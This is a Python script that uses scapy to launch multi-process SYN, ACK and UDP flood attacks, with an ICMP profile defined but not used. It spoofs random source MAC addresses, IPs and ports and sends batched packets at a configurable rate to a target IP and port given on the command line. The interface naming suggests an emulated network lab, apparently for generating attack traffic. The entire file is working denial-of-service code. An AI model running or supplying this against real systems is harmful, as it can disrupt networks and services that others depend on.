#!/usr/bin/env python3
import sys
import os
import time
import random
import math
from multiprocessing import Process
from scapy.all import *
from scapy.layers.inet import *

# 配置参数（根据实际拓扑修改）
TARGET_MAC = "00:00:00:00:00:05"  # 目标MAC地址
IFACE = "h1-eth0"                 # 攻击节点出口网卡
BATCH_SIZE = 100                 # 每批数据包数量

# 攻击类型配置
ATTACK_PROFILES = {
    "syn": {
        "proto": TCP,
        "flags": "S",
        "base_header_size": 54,  # Ethernet(14) + IP(20) + TCP(20)
        "prefix": "SYNFloodAttack"
    },
    "ack": {
        "proto": TCP,
        "flags": "A",
        "base_header_size": 54,
        "prefix": "ACKFloodAttack"
    },
    "udp": {
        "proto": UDP,
        "flags": None,
        "base_header_size": 42,  # Ethernet(14) + IP(20) + UDP(8)
        "prefix": "UDPFloodAttack"
    },
    "icmp": {
        "proto": ICMP,
        "flags": None,
        "base_header_size": 42,
        "prefix": "ICMPFloodAttack"

    }
}

def generate_batch_sources(batch_size):
    """批量生成随机源IP和端口"""
    return [
        (f"10.0.0.{random.randint(10, 254)}", random.randint(1024, 49151))
        for _ in range(batch_size)
    ]

def construct_l2_batch(attack_type, dst_mac, dst_ip, dst_port, min_size, max_size, batch_size):
    """构造批量二层数据包"""
    profile = ATTACK_PROFILES[attack_type]
    src_macs = [RandMAC() for _ in range(batch_size)]
    src_ips = generate_batch_sources(batch_size)
    
    base_size = profile["base_header_size"]
    
    
    batch = []
    for i in range(batch_size):
        # 生成负载
        avg_payload = max(0, random.randint(min_size, max_size) - base_size)
        payload = profile["prefix"].encode() + os.urandom(
            max(0, avg_payload - len(profile["prefix"]))
        )
        
        # 构造协议栈
        ether = Ether(src=src_macs[i], dst=dst_mac)
        ip = IP(src=src_ips[i][0], dst=dst_ip, ttl=random.randint(30, 128))
        
        if profile["proto"] == TCP:
            transport = TCP(sport=src_ips[i][1], dport=dst_port, flags=profile["flags"])
        elif profile["proto"] == UDP:
            transport = UDP(sport=src_ips[i][1], dport=54)
        elif profile["proto"] == ICMP:
            transport = ICMP()
        
        batch.append(ether / ip / transport / Raw(load=payload))
    
    return batch

def attack_process(attack_type, dst_mac, dst_ip, dst_port, duration, rate, min_size, max_size, iface):
    """单个攻击进程"""
    total_packets = int(duration * rate)
    num_batches = math.ceil(total_packets / BATCH_SIZE)
    packets_per_batch = min(BATCH_SIZE, total_packets)

    sent_packets = 0
    start_time = time.time()

    while sent_packets < total_packets:
        remaining = total_packets - sent_packets
        current_batch_size = BATCH_SIZE if remaining >= BATCH_SIZE else remaining

        batch = construct_l2_batch(
            attack_type, dst_mac, dst_ip, dst_port,
            min_size, max_size, current_batch_size
        )

        sendpfast(batch, pps=rate, iface=iface, file_cache=True)
        sent_packets += current_batch_size

        elapsed = time.time() - start_time
        expected_elapsed = sent_packets / rate
        if expected_elapsed > elapsed:
            time.sleep(expected_elapsed - elapsed)
        
def main():
    if len(sys.argv) != 8:
        # print(f"Usage: {sys.argv[0]} <dst_ip> <dst_port> <duration> <rate> <min_size> <max_size>")
        sys.exit(1)
    
    dst_ip = sys.argv[1]
    dst_port = int(sys.argv[2])
    duration = float(sys.argv[3])
    rate = float(sys.argv[4])
    min_size = int(sys.argv[5])
    max_size = int(sys.argv[6])
    iface = sys.argv[7]
    
    dst_mac = TARGET_MAC

    processes = []
    for attack_type in ['syn', 'ack', 'udp']:
        p = Process(
            target=attack_process,
            args=(attack_type, dst_mac, dst_ip, dst_port, duration, rate, min_size, max_size, iface)
        )
        processes.append(p)
        p.start()
    
    for p in processes:
        p.join()

if __name__ == "__main__":
    main()
